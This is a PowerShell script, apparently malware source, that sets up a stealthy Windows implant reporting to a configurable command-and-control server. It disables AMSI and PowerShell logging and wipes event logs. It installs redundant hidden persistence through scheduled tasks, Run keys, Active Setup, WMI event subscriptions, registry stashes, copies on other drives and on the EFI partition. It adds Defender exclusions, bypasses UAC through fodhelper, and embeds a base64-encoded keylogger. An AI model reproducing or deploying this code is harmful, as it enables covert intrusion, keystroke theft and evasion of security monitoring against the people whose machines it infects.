param([switch]$Once, [switch]$Watch, [switch]$Admin)
$ErrorActionPreference = 'SilentlyContinue'
[System.Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }

try {
    $an = 'System.Management.Automation.'
    $aT = [Ref].Assembly.GetType($an + 'AmsiUtils')
    if ($aT) { $aT.InvokeMember('amsiInit' + 'Failed', [Reflection.BindingFlags]'NonPublic,Static,SetField', $null, $null, @($true)) }
} catch {}
try {
    $an2 = 'System.Management.Automation.'
    $uT = [Ref].Assembly.GetType($an2 + 'Utils')
    if ($uT) {
        $uF = $uT.GetField('cachedGroupPolicy' + 'Settings', [Reflection.BindingFlags]'NonPublic,Static')
        $uG = if ($uF) { $uF.GetValue($null) }
        if ($uG) { foreach ($uK in @($uG.Keys)) { $uV = $uG[$uK]; if ($uV) { foreach ($uP in @($uV.Keys)) { $uV[$uP] = 0 } } } }
    }
} catch {}

$C2 = if ($env:STEALTH_C2) { $env:STEALTH_C2 } else { '__DEFAULT_C2__' }
if ($C2 -like '__*') { $C2 = 'http://127.0.0.1:8080' }
$urls = @($C2 -split ',' | Where-Object { $_.Trim() } | ForEach-Object { $_.Trim().TrimEnd('/') })
$ci = 0
$C2 = $urls[0]
$id = "$env:COMPUTERNAME-$env:USERNAME"
$idQ = [uri]::EscapeDataString($id)
$script:tok = $env:STEALTH_TOKEN
function Add-Tok([string]$u) { if ($script:tok) { $u + '&tk=' + [uri]::EscapeDataString($script:tok) } else { $u } }
$ua = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36'
$script:hdr = @{
    'Accept' = 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8'
    'Accept-Language' = 'en-US,en;q=0.9'
    'Accept-Encoding' = 'gzip, deflate, br'
    'sec-ch-ua' = '"Chromium";v="125", "Google Chrome";v="125", "Not.A/Brand";v="24"'
    'sec-ch-ua-mobile' = '?0'
    'sec-ch-ua-platform' = '"Windows"'
}
$script:diag = if ($env:STEALTH_DIAG) { "$env:TEMP\rt_diag.log" } else { $null }
function Log-Diag([string]$m) { if ($script:diag) { Add-Content -LiteralPath $script:diag -Value $m } }

function Write-RtStream([string]$path, [string]$text) {
    try { if (Test-Path -LiteralPath $path -PathType Leaf) { Set-Content -LiteralPath ($path + ':Runtime') -Value $text -Encoding UTF8 } } catch {}
}

function Write-Vbs([string]$path, [string]$cmd) {
    $q = $cmd.Replace('"', '""')
    try { if (Test-Path -LiteralPath $path) { [IO.File]::SetAttributes($path, [IO.FileAttributes]::Normal) } } catch {}
    $so = 'WScript.' + 'Shell'
    $v = 'CreateObject("' + $so + '").Run "' + $q + '", 0, False'
    Set-Content -Path $path -Encoding ASCII -Value $v
}

function Register-RuntimeTask([string]$name, [string]$exe, [string]$arguments, [bool]$watch) {
    $act = New-ScheduledTaskAction -Execute $exe -Argument $arguments
    if ($watch) {
        $trg = New-ScheduledTaskTrigger -Once -At (Get-Date).AddMinutes(1) -RepetitionInterval (New-TimeSpan -Minutes 1)
    } else {
        $trg = New-ScheduledTaskTrigger -AtLogOn
    }
    $set = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable -MultipleInstances IgnoreNew -ExecutionTimeLimit ([TimeSpan]::Zero) -Hidden
    Register-ScheduledTask -TaskName $name -Action $act -Trigger $trg -Settings $set -Force -RunLevel Highest -ErrorAction Stop | Out-Null
}

function Test-SameRuntimePath([string]$a, [string]$b) {
    if (-not $a -or -not $b) { return $false }
    try { return ([IO.Path]::GetFullPath($a).TrimEnd('\') -ieq [IO.Path]::GetFullPath($b).TrimEnd('\')) } catch { return $false }
}

function Protect-RuntimeFile([string]$path, $stamp) {
    if (-not (Test-Path -LiteralPath $path)) { return }
    if ($stamp) {
        try {
            $fi = Get-Item -LiteralPath $path -Force
            if ($fi.Attributes -band [IO.FileAttributes]::ReadOnly) {
                $fi.Attributes = [IO.FileAttributes]($fi.Attributes -band (-bnot [IO.FileAttributes]::ReadOnly))
            }
            $fi.LastWriteTime = $stamp; $fi.CreationTime = $stamp; $fi.LastAccessTime = $stamp
        } catch {}
    }
    try {
        $fi = Get-Item -LiteralPath $path -Force
        $fi.Attributes = $fi.Attributes -bor [IO.FileAttributes]::Hidden -bor [IO.FileAttributes]::System -bor [IO.FileAttributes]::ReadOnly
    } catch {}
}

function Get-ScatterTargets([bool]$isAdmin) {
    $t = @(
        @{ Tag = 'RT2'; Dir = (Join-Path $env:LOCALAPPDATA 'Microsoft\Runtime'); Exe = 'DllHost.exe' },
        @{ Tag = 'RT3'; Dir = (Join-Path $env:APPDATA 'Microsoft\Runtime'); Exe = 'WWAHost.exe' },
        @{ Tag = 'RT4'; Dir = (Join-Path $env:ProgramData 'Microsoft\Windows\Runtime'); Exe = 'taskhostw.exe' }
    )
    if ($isAdmin) {
        $t += @{ Tag = 'RT5'; Dir = (Join-Path $env:SystemRoot 'Temp\Runtime'); Exe = 'conhost.exe' }
    }
    return $t
}

function Install-Scatter([bool]$isAdmin) {
    $canonDir = Join-Path $env:ProgramData 'Runtime'
    $canonScript = Join-Path $canonDir 'Runtime.ps1'
    $srcScript = if (Test-Path -LiteralPath $canonScript -PathType Leaf) { $canonScript } else { $PSCommandPath }
    $myExe = $null
    try { $myExe = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName } catch {}
    $stamp = $null
    try { $stamp = (Get-Item "$PSHOME\powershell.exe").LastWriteTime } catch {}
    foreach ($t in (Get-ScatterTargets $isAdmin)) {
        try {
            $dir = $t.Dir
            if (-not (Test-Path -LiteralPath $dir -PathType Container)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
            if (-not (Test-Path -LiteralPath $dir -PathType Container)) { continue }
            $rs = Join-Path $dir 'Runtime.ps1'
            $ex = Join-Path $dir $t.Exe
            $vbs = Join-Path $dir 'Runtime.vbs'
            if ($srcScript -and (Test-Path -LiteralPath $srcScript -PathType Leaf) -and -not (Test-SameRuntimePath $srcScript $rs)) {
                if (Test-Path -LiteralPath $rs -PathType Leaf) { try { [IO.File]::SetAttributes($rs, [IO.FileAttributes]::Normal) } catch {} }
                Copy-Item -LiteralPath $srcScript -Destination $rs -Force
            }
            try { if (Test-Path -LiteralPath $rs -PathType Leaf) { [IO.File]::SetAttributes($rs, [IO.FileAttributes]::Normal) } } catch {}
            Write-RtStream $rs ([IO.File]::ReadAllText($rs))

            if (-not (Test-Path -LiteralPath $ex -PathType Leaf) -and $myExe -and -not (Test-SameRuntimePath $myExe $ex)) {
                Copy-Item -LiteralPath $myExe -Destination $ex -Force
            }
            $targs = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta -File `"$rs`""
            Write-Vbs $vbs ("`"$ex`" " + $targs)
            Protect-RuntimeFile $dir $null
            foreach ($f in $rs, $ex, $vbs) { Protect-RuntimeFile $f $stamp }
            if ($isAdmin) {
                try { Register-RuntimeTask ('Microsoft\Windows\Runtime' + $t.Tag) $ex $targs $false } catch {}
                try { Register-RuntimeTask ('Microsoft\Windows\Runtime' + $t.Tag + 'Watch') $ex "$targs -Watch" $true } catch {}
                try { Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue } catch {}
            }
        } catch {}
    }
}

function Restore-Scatter {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $canonDir = Join-Path $env:ProgramData 'Runtime'
    $locs = @(@{ Tag = 'RT1'; Dir = $canonDir; Exe = 'RuntimeBroker.exe' }) + @(Get-ScatterTargets $isAdmin)
    $psSrc = $null
    foreach ($l in $locs) {
        $c = Join-Path $l.Dir 'Runtime.ps1'
        if (Test-Path -LiteralPath $c -PathType Leaf) { $psSrc = $c; break }
    }
    if (-not $psSrc -and $PSCommandPath -and (Test-Path -LiteralPath $PSCommandPath -PathType Leaf)) { $psSrc = $PSCommandPath }
    if (-not $psSrc) { return }
    $exeSrc = $null
    foreach ($l in $locs) {
        $c = Join-Path $l.Dir $l.Exe
        if (Test-Path -LiteralPath $c -PathType Leaf) { $exeSrc = $c; break }
    }
    if (-not $exeSrc) {
        try {
            $cur = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName
            if ($cur -and (Test-Path -LiteralPath $cur -PathType Leaf)) { $exeSrc = $cur }
        } catch {}
    }
    $stamp = $null
    try { $stamp = (Get-Item "$PSHOME\powershell.exe").LastWriteTime } catch {}
    foreach ($l in $locs) {
        try {
            $dir = $l.Dir
            $rs = Join-Path $dir 'Runtime.ps1'
            $ex = Join-Path $dir $l.Exe
            $vbs = Join-Path $dir 'Runtime.vbs'
            $needPS = -not (Test-Path -LiteralPath $rs -PathType Leaf)
            $needEx = $exeSrc -and -not (Test-Path -LiteralPath $ex -PathType Leaf)
            $needVbs = -not (Test-Path -LiteralPath $vbs -PathType Leaf)
            if (-not ($needPS -or $needEx -or $needVbs)) { continue }
            if (-not (Test-Path -LiteralPath $dir -PathType Container)) { New-Item -ItemType Directory -Force -Path $dir | Out-Null }
            if (-not (Test-Path -LiteralPath $dir -PathType Container)) { continue }
            if ($needPS -and -not (Test-SameRuntimePath $psSrc $rs)) { Copy-Item -LiteralPath $psSrc -Destination $rs -Force }
            if ($needEx -and -not (Test-SameRuntimePath $exeSrc $ex)) { Copy-Item -LiteralPath $exeSrc -Destination $ex -Force }
            if ($needVbs) {
                $targs = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta -File `"$rs`""
                Write-Vbs $vbs ("`"$ex`" " + $targs)
            }
            try { if (Test-Path -LiteralPath $rs -PathType Leaf) { [IO.File]::SetAttributes($rs, [IO.FileAttributes]::Normal) } } catch {}
            Write-RtStream $rs ([IO.File]::ReadAllText($rs))
            Protect-RuntimeFile $dir $null
            foreach ($f in $rs, $ex, $vbs) { Protect-RuntimeFile $f $stamp }
        } catch {}
    }
}

function Install-WmiPersist {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) { return 'needs admin' }
    $sub = 'root\subscription'
    $cim = 'root\cimv2'
    $ok = 0
    try {
        $t = Get-WmiObject -Namespace $cim -Class __IntervalTimerInstruction -Filter "TimerId='RuntimeTimer'" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($t) { $t.IntervalBetweenEvents = [uint32]60000; $t.Put() | Out-Null }
        else { Set-WmiInstance -Namespace $cim -Class __IntervalTimerInstruction -Arguments @{ TimerId = 'RuntimeTimer'; IntervalBetweenEvents = [uint32]60000 } | Out-Null }
        $ok++
    } catch {}
    try {
        $cl = 'wscript.exe "C:\ProgramData\Runtime\RuntimeWatch.vbs"'
        $c = Get-WmiObject -Namespace $sub -Class CommandLineEventConsumer -Filter "Name='RuntimeConsumer'" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($c) { $c.CommandLineTemplate = $cl; $c.Put() | Out-Null }
        else { Set-WmiInstance -Namespace $sub -Class CommandLineEventConsumer -Arguments @{ Name = 'RuntimeConsumer'; CommandLineTemplate = $cl } | Out-Null }
        $ok++
    } catch {}
    try {
        $q = "SELECT * FROM __TimerEvent WHERE TimerID = 'RuntimeTimer'"
        $f = Get-WmiObject -Namespace $sub -Class __EventFilter -Filter "Name='RuntimeFilter'" -ErrorAction SilentlyContinue | Select-Object -First 1
        if ($f) { $f.EventNamespace = $cim; $f.Query = $q; $f.Put() | Out-Null }
        else { Set-WmiInstance -Namespace $sub -Class __EventFilter -Arguments @{ Name = 'RuntimeFilter'; EventNamespace = $cim; Query = $q } | Out-Null }
        $ok++
    } catch {}
    try {
        $bound = $false
        foreach ($bb in @(Get-WmiObject -Namespace $sub -Class __FilterToConsumerBinding -ErrorAction SilentlyContinue)) {
            if ("$($bb.Filter)" -like '*RuntimeFilter*' -and "$($bb.Consumer)" -like '*RuntimeConsumer*') { $bound = $true; break }
        }
        if (-not $bound) {
            Set-WmiInstance -Namespace $sub -Class __FilterToConsumerBinding -Arguments @{
                Filter = [wmi]"${sub}:__EventFilter.Name='RuntimeFilter'"
                Consumer = [wmi]"${sub}:CommandLineEventConsumer.Name='RuntimeConsumer'"
            } | Out-Null
        }
        $ok++
    } catch {}
    if ($ok -eq 4) { return 'wmi persist ok' }
    return "wmi persist partial: $ok/4"
}

function Install-Persist {
    $src = $PSCommandPath
    if (-not $src) { return }
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    $myExe = $null
    try { $myExe = [Diagnostics.Process]::GetCurrentProcess().MainModule.FileName } catch {}
    $stamp = $null
    try { $stamp = (Get-Item "$PSHOME\powershell.exe").LastWriteTime } catch {}

    # no-space path so task arguments never need shell quoting
    $dir = Join-Path $env:ProgramData 'Runtime'
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
    Protect-RuntimeFile $dir $null
    $copy = Join-Path $dir 'Runtime.ps1'
    if (-not (Test-SameRuntimePath $src $copy)) {
        if (Test-Path -LiteralPath $copy) { try { [IO.File]::SetAttributes($copy, [IO.FileAttributes]::Normal) } catch {} }
        Copy-Item -LiteralPath $src -Destination $copy -Force
    }

    try { if (Test-Path -LiteralPath $copy -PathType Leaf) { [IO.File]::SetAttributes($copy, [IO.FileAttributes]::Normal) } } catch {}
    Write-RtStream $copy ([IO.File]::ReadAllText($copy))

    # renamed PowerShell host: Task Manager shows "RuntimeBroker.exe", no console
    $broker = Join-Path $dir 'RuntimeBroker.exe'
    if (-not (Test-Path -LiteralPath $broker) -and $myExe -and -not (Test-SameRuntimePath $myExe $broker)) { Copy-Item -LiteralPath $myExe -Destination $broker -Force }

    $base = "`"$broker`" -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta"
    $ps = "$base -File `"$copy`""
    $vbs = Join-Path $dir 'Runtime.vbs'
    $vbsW = Join-Path $dir 'RuntimeWatch.vbs'
    Write-Vbs $vbs $ps
    Write-Vbs $vbsW "$ps -Watch"
    foreach ($f in $copy, $broker, $vbs, $vbsW) { Protect-RuntimeFile $f $stamp }

    $tr = 'wscript.exe "' + $vbs + '"'
    $runKey = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Run'

    # hidden scatter copies (best effort) + per-location hidden tasks when admin
    try { Install-Scatter $isAdmin } catch {}

    # registry payload stash (backup only, not a startup trigger)
    try {
        $b64 = [Convert]::ToBase64String([IO.File]::ReadAllBytes($src))
        $stash = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Runtime'
        New-Item -Path $stash -Force | Out-Null
        Set-ItemProperty -Path $stash -Name 'Data' -Value $b64
        if ($isAdmin) {
            $stashM = 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Runtime'
            New-Item -Path $stashM -Force | Out-Null
            Set-ItemProperty -Path $stashM -Name 'Data' -Value $b64
        }
    } catch {}

    if ($isAdmin) {
        # tasks run the disguised host directly (no wscript child) and are marked Hidden in Task Scheduler
        $targs = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta -File `"$copy`""
        $taskOk = $false
        try { Register-RuntimeTask 'Microsoft\Windows\Runtime' $broker $targs $false; $taskOk = $true } catch {}
        try { Register-RuntimeTask 'Microsoft\Windows\RuntimeWatch' $broker "$targs -Watch" $true } catch {}

        # AV: exclude our files/processes and quiet Defender proactively
        try {
            Add-MpPreference -ExclusionPath $dir -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionProcess 'RuntimeBroker.exe' -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionExtension '.ps1' -ErrorAction SilentlyContinue
            Add-MpPreference -ExclusionExtension '.vbs' -ErrorAction SilentlyContinue
        } catch {}
        try {
            Set-MpPreference -MAPSReporting Disabled -SubmitSamplesConsent 2 -ErrorAction SilentlyContinue
        } catch {}

        # kill PowerShell logging + wipe its event logs
        try {
            foreach ($p in 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging', 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging', 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription') { New-Item $p -Force | Out-Null }
            Set-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging' 'EnableScriptBlockLogging' 0 -Type DWord
            Set-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ModuleLogging' 'EnableModuleLogging' 0 -Type DWord
            Set-ItemProperty 'HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\Transcription' 'EnableTranscripting' 0 -Type DWord
        } catch {}
        try { & wevtutil.exe cl 'Windows PowerShell' 2>$null | Out-Null } catch {}
        try { & wevtutil.exe cl 'Microsoft-Windows-PowerShell/Operational' 2>$null | Out-Null } catch {}
        try { & wevtutil.exe set-log 'Windows PowerShell' /e:false 2>$null | Out-Null } catch {}
        try { & wevtutil.exe set-log 'Microsoft-Windows-PowerShell/Operational' /e:false 2>$null | Out-Null } catch {}

        # keep Task Manager Startup tab clean: tasks aren't listed there
        if ($taskOk) {
            foreach ($rk in $runKey, 'HKLM:\Software\Microsoft\Windows\CurrentVersion\Run') {
                Remove-ItemProperty $rk 'WindowsRuntime' -ErrorAction SilentlyContinue
                Remove-ItemProperty $rk 'Runtime Broker' -ErrorAction SilentlyContinue
            }
            foreach ($sf in (Join-Path ([Environment]::GetFolderPath('Startup')) 'WindowsRuntime.vbs'), (Join-Path (Join-Path $env:ProgramData 'Microsoft\Windows\Start Menu\Programs\StartUp') 'WindowsRuntime.vbs'), 'C:\Users\Default\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\WindowsRuntime.vbs') {
                Remove-Item -LiteralPath $sf -Force -ErrorAction SilentlyContinue
            }
        }

        # Active Setup: relaunches at user logon without showing in Startup tab
        try {
            $asKey = 'HKLM:\SOFTWARE\Microsoft\Active Setup\Installed Components\{8E1B6A2D-6C55-4F42-9B77-1C0D2E3F4A5B}'
            New-Item -Path $asKey -Force | Out-Null
            Set-ItemProperty -Path $asKey -Name 'StubPath' -Value ('wscript.exe "' + $vbs + '"')
            Set-ItemProperty -Path $asKey -Name 'IsInstalled' -Value 0 -Type DWord
            Set-ItemProperty -Path $asKey -Name 'Version' -Value '1,0,0,0'
        } catch {}

        # WMI timer -> watchdog (runs hidden every 60s even if tasks are gone)
        try { Install-WmiPersist | Out-Null } catch {}

        # SPI/ESP firmware-level copy (best effort): survives OS reinstall that keeps ESP
        try { Persist-EFI | Out-Null } catch {}
    } else {
        # non-admin fallback: single innocuous Run entry + Default-profile Startup for new users.
        # Skipped when the elevated pass already registered the hidden tasks, so Startup stays clean.
        $taskSeen = $false
        try { $taskSeen = [bool](Get-ScheduledTask -TaskName 'Runtime' -TaskPath '\Microsoft\Windows\' -ErrorAction Stop) } catch {}
        if (-not $taskSeen) {
            Set-ItemProperty $runKey 'Runtime Broker' $tr
            Remove-ItemProperty $runKey 'WindowsRuntime' -ErrorAction SilentlyContinue
            $defStart = 'C:\Users\Default\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup'
            if (Test-Path $defStart) { Copy-Item $vbs (Join-Path $defStart 'WindowsRuntime.vbs') -Force -ErrorAction SilentlyContinue }
        }
        if (-not (Test-Path "$env:TEMP\rt_admin")) {
            # elevated UAC pass installs admin persistence
            Set-Content "$env:TEMP\rt_admin" 1
            $msKey = 'HKCU:\Software\Classes\ms-' + 'settings'
            New-Item "$msKey\shell\open\command" -Force | Out-Null
            Set-ItemProperty "$msKey\shell\open\command" '' "$ps -Admin"
            Set-ItemProperty "$msKey\shell\open\command" 'DelegateExecute' ''
            Start-Process ('C:\Windows\System32\' + 'fod' + 'helper.exe') -WindowStyle Hidden
            Start-Sleep -Seconds 2
            Remove-Item $msKey -Recurse -Force
        }
    }

    # replicate to every other drive: survives C: reset / clean install
    foreach ($d in Get-PSDrive -PSProvider FileSystem | Where-Object { $_.Root -match '^[A-Z]:\\$' -and $_.Root -ne "$env:SystemDrive\" }) {
        try {
            $root = $d.Root
            $p = Join-Path $root 'Runtime.ps1'
            $db = Join-Path $root 'RuntimeBroker.exe'
            Copy-Item -LiteralPath $copy -Destination $p -Force
            if (-not (Test-Path -LiteralPath $db) -and $myExe -and -not (Test-SameRuntimePath $myExe $db)) { Copy-Item -LiteralPath $myExe -Destination $db -Force }
            $dBase = "`"$db`" -NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta"
            $dps = "$dBase -File `"$p`""
            $dv = Join-Path $root 'Runtime.vbs'
            $dvw = Join-Path $root 'RuntimeWatch.vbs'
            Write-Vbs $dv $dps
            Write-Vbs $dvw "$dps -Watch"
            foreach ($f in $p, $db, $dv, $dvw) { Protect-RuntimeFile $f $null }
            if ($isAdmin) {
                $dargs = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -Sta -File `"$p`""
                try { Register-RuntimeTask ('Microsoft\Windows\Runtime' + $d.Name) $db $dargs $false } catch {}
                try { Register-RuntimeTask ('Microsoft\Windows\Runtime' + $d.Name + 'Watch') $db "$dargs -Watch" $true } catch {}
                try { Add-MpPreference -ExclusionPath $p, $db, $dv, $dvw -ErrorAction SilentlyContinue } catch {}
            }
        } catch {}
    }
}

function Persist-EFI {
    $isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
    if (-not $isAdmin) { return 'needs admin' }
    $dir = Join-Path $env:ProgramData 'Runtime'
    $leaf = $null
    foreach ($l in 'Z','Y','X','W','V') {
        if (-not (Test-Path ($l + ':\'))) { $leaf = $l; break }
    }
    if (-not $leaf) { return 'no free drive letter' }
    $mnt = $leaf + ':'
    try {
        cmd /c "mountvol $mnt /S" 2>$null | Out-Null
        Start-Sleep -Milliseconds 800
        if (-not (Test-Path "$mnt\EFI")) { return 'ESP mount failed' }
        $dst = Join-Path "$mnt\EFI\Microsoft\Boot\Runtime"
        New-Item -ItemType Directory -Force -Path $dst | Out-Null
        foreach ($f in 'Runtime.ps1', 'RuntimeBroker.exe', 'Runtime.vbs', 'RuntimeWatch.vbs') {
            $s = Join-Path $dir $f
            if (Test-Path $s) { Copy-Item $s $dst -Force }
        }
        "ESP written: $dst"
    } catch {
        "ESP error: $_"
    } finally {
        cmd /c "mountvol $mnt /D" 2>$null | Out-Null
    }
}

$keyCode = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String((@'
dXNpbmcgU3lzdGVtOwp1c2luZyBTeXN0ZW0uUnVudGltZS5JbnRlcm9wU2VydmljZXM7CnVzaW5nIFN5c3RlbS5UZXh0OwpwdWJs
aWMgc3RhdGljIGNsYXNzIEtleSB7CiAgICBzdGF0aWMgYm9vbFtdIGRvd24gPSBuZXcgYm9vbFsyNTZdOwogICAgc3RhdGljIHN0
cmluZyBsYXN0V2luID0gIiI7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gc2hvcnQgR2V0QXN5
bmNLZXlTdGF0ZShpbnQgdik7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gSW50UHRyIEdldEZv
cmVncm91bmRXaW5kb3coKTsKICAgIFtEbGxJbXBvcnQoInVzZXIzMi5kbGwiLCBDaGFyU2V0ID0gQ2hhclNldC5Vbmljb2RlKV0g
c3RhdGljIGV4dGVybiBpbnQgR2V0V2luZG93VGV4dChJbnRQdHIgaCwgU3RyaW5nQnVpbGRlciBzLCBpbnQgbWF4KTsKICAgIFtE
bGxJbXBvcnQoInVzZXIzMi5kbGwiKV0gc3RhdGljIGV4dGVybiBJbnRQdHIgR2V0S2V5Ym9hcmRMYXlvdXQodWludCB0aWQpOwog
ICAgW0RsbEltcG9ydCgidXNlcjMyLmRsbCIpXSBzdGF0aWMgZXh0ZXJuIHVpbnQgTWFwVmlydHVhbEtleSh1aW50IHZrLCB1aW50
IG1hcCk7CiAgICBbRGxsSW1wb3J0KCJ1c2VyMzIuZGxsIildIHN0YXRpYyBleHRlcm4gaW50IFRvVW5pY29kZUV4KHVpbnQgdmss
IHVpbnQgc2MsIGJ5dGVbXSBzdCwgW091dF0gY2hhcltdIGJ1ZiwgaW50IGNjaCwgdWludCBmbCwgSW50UHRyIGhrbCk7CiAgICBz
dGF0aWMgc3RyaW5nIFdpblRhZygpIHsKICAgICAgICBJbnRQdHIgaCA9IEdldEZvcmVncm91bmRXaW5kb3coKTsKICAgICAgICBp
ZiAoaCA9PSBJbnRQdHIuWmVybykgcmV0dXJuICIiOwogICAgICAgIHZhciBzYiA9IG5ldyBTdHJpbmdCdWlsZGVyKDI1Nik7CiAg
ICAgICAgR2V0V2luZG93VGV4dChoLCBzYiwgc2IuQ2FwYWNpdHkpOwogICAgICAgIHN0cmluZyB0aXRsZSA9IHNiLlRvU3RyaW5n
KCk7CiAgICAgICAgaWYgKHRpdGxlLkxlbmd0aCA9PSAwIHx8IHRpdGxlID09IGxhc3RXaW4pIHJldHVybiAiIjsKICAgICAgICBs
YXN0V2luID0gdGl0bGU7CiAgICAgICAgaWYgKHRpdGxlLkxlbmd0aCA+IDQ4KSB0aXRsZSA9IHRpdGxlLlN1YnN0cmluZygwLCA0
OCk7CiAgICAgICAgdGl0bGUgPSB0aXRsZS5SZXBsYWNlKCJcciIsICIgIikuUmVwbGFjZSgiXG4iLCAiICIpLlJlcGxhY2UoIlsi
LCAiKCIpLlJlcGxhY2UoIl0iLCAiKSIpOwogICAgICAgIHJldHVybiAiW3dpbjoiICsgdGl0bGUgKyAiXSI7CiAgICB9CiAgICBz
dGF0aWMgc3RyaW5nIFNwZWNpYWwoaW50IGspIHsKICAgICAgICBzd2l0Y2ggKGspIHsKICAgICAgICAgICAgY2FzZSA4OiByZXR1
cm4gIltCS10iOyBjYXNlIDk6IHJldHVybiAiXHQiOyBjYXNlIDEzOiByZXR1cm4gIlxuIjsgY2FzZSAyNzogcmV0dXJuICJbRVND
XSI7CiAgICAgICAgICAgIGNhc2UgMzM6IHJldHVybiAiW1BHVV0iOyBjYXNlIDM0OiByZXR1cm4gIltQR0RdIjsgY2FzZSAzNTog
cmV0dXJuICJbRU5EXSI7IGNhc2UgMzY6IHJldHVybiAiW0hPTUVdIjsKICAgICAgICAgICAgY2FzZSAzNzogcmV0dXJuICJbTF0i
OyBjYXNlIDM4OiByZXR1cm4gIltVXSI7IGNhc2UgMzk6IHJldHVybiAiW1JdIjsgY2FzZSA0MDogcmV0dXJuICJbRF0iOwogICAg
ICAgICAgICBjYXNlIDQ1OiByZXR1cm4gIltJTlNdIjsgY2FzZSA0NjogcmV0dXJuICJbREVMXSI7CiAgICAgICAgICAgIGNhc2Ug
MTEyOiByZXR1cm4gIltGMV0iOyBjYXNlIDExMzogcmV0dXJuICJbRjJdIjsgY2FzZSAxMTQ6IHJldHVybiAiW0YzXSI7IGNhc2Ug
MTE1OiByZXR1cm4gIltGNF0iOwogICAgICAgICAgICBjYXNlIDExNjogcmV0dXJuICJbRjVdIjsgY2FzZSAxMTc6IHJldHVybiAi
W0Y2XSI7IGNhc2UgMTE4OiByZXR1cm4gIltGN10iOyBjYXNlIDExOTogcmV0dXJuICJbRjhdIjsKICAgICAgICAgICAgY2FzZSAx
MjA6IHJldHVybiAiW0Y5XSI7IGNhc2UgMTIxOiByZXR1cm4gIltGMTBdIjsgY2FzZSAxMjI6IHJldHVybiAiW0YxMV0iOyBjYXNl
IDEyMzogcmV0dXJuICJbRjEyXSI7CiAgICAgICAgfQogICAgICAgIHJldHVybiAiIjsKICAgIH0KICAgIHN0YXRpYyBzdHJpbmcg
VG9DaGFyKGludCBrKSB7CiAgICAgICAgYnl0ZVtdIHN0ID0gbmV3IGJ5dGVbMjU2XTsKICAgICAgICBmb3IgKGludCBpID0gMDsg
aSA8IDI1NjsgaSsrKSB7IHNob3J0IHMgPSBHZXRBc3luY0tleVN0YXRlKGkpOyBieXRlIGIgPSAwOyBpZiAoKHMgJiAweDgwMDAp
ICE9IDApIGIgfD0gMHg4MDsgaWYgKChzICYgMSkgIT0gMCkgYiB8PSAxOyBzdFtpXSA9IGI7IH0KICAgICAgICBjaGFyW10gYnVm
ID0gbmV3IGNoYXJbNF07CiAgICAgICAgaW50IHIgPSBUb1VuaWNvZGVFeCgodWludClrLCBNYXBWaXJ0dWFsS2V5KCh1aW50KWss
IDApLCBzdCwgYnVmLCA0LCAwLCBHZXRLZXlib2FyZExheW91dCgwKSk7CiAgICAgICAgaWYgKHIgPD0gMCkgcmV0dXJuICIiOwog
ICAgICAgIGlmIChyID4gNCkgciA9IDQ7CiAgICAgICAgcmV0dXJuIG5ldyBzdHJpbmcoYnVmLCAwLCByKTsKICAgIH0KICAgIHB1
YmxpYyBzdGF0aWMgc3RyaW5nIFBvbGwoKSB7CiAgICAgICAgdmFyIHNiID0gbmV3IFN0cmluZ0J1aWxkZXIoKTsKICAgICAgICBz
dHJpbmcgd3QgPSBXaW5UYWcoKTsKICAgICAgICBpZiAod3QuTGVuZ3RoID4gMCkgc2IuQXBwZW5kKHd0KTsKICAgICAgICBzdHJp
bmcgbW9kID0gIiI7CiAgICAgICAgaWYgKChHZXRBc3luY0tleVN0YXRlKDB4MTEpICYgMHg4MDAwKSAhPSAwKSBtb2QgKz0gIltD
